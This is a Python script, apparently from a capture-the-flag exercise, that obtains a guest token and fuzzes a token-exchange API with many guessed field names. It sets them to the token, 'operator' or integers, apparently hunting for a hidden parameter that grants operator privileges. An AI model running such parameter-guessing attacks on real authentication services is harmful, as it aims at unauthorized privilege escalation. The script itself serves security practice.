#!/usr/bin/env python3
"""CamelCase/PascalCase variant shotgun on /api/token/exchange (burp names are snake_case)."""
import sys, json, re, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def camel(s):
    parts = re.split(r'[_\-\s]+', s)
    if not parts: return s
    return parts[0].lower() + ''.join(p[:1].upper() + p[1:] for p in parts[1:] if p)
def pascal(s):
    c = camel(s); return c[:1].upper() + c[1:]

TOKENISH = re.compile(r"(tok|token|jwt|assert|cred|code|ticket|secret|bearer|auth|sig|pass|key)", re.I)

def main():
    base = json.load(open('/home/thinh/ctf/bypassctf/scratch/73/exchange_field_cands.json'))
    cands = set(base)
    for b in base:
        cands.add(camel(b)); cands.add(pascal(b))
    cands.update(["guestToken","operatorToken","accessToken","subjectToken","refreshToken","idToken",
                  "tokenType","subjectTokenType","requestedTokenType","requestedRole","targetRole",
                  "grantType","clientId","clientSecret","apiKey","xToken","t","g","gt","tok","jwt",
                  "accessCode","operatorCode","reviewCode","incidentCode","sessionId","guest_token"])
    cands.discard("")
    st, hd, b = gw.http_post_json("/api/session", {})
    tok = json.loads(b)["guest_token"]
    time.sleep(0.8)
    print("cands", len(cands), flush=True)
    for tag, mode in [("alltok","alltok"), ("heur","heur"), ("allint","allint")]:
        body = {}
        for f in cands:
            if mode == "alltok": body[f] = tok
            elif mode == "heur": body[f] = tok if TOKENISH.search(f) else "operator"
            else: body[f] = 12345
        st, hd, b = gw.http_post_json("/api/token/exchange", body, timeout=30)
        print(tag, "n", len(body), "=>", st, b[:200], flush=True)
        time.sleep(1.0)

if __name__ == '__main__':
    main()
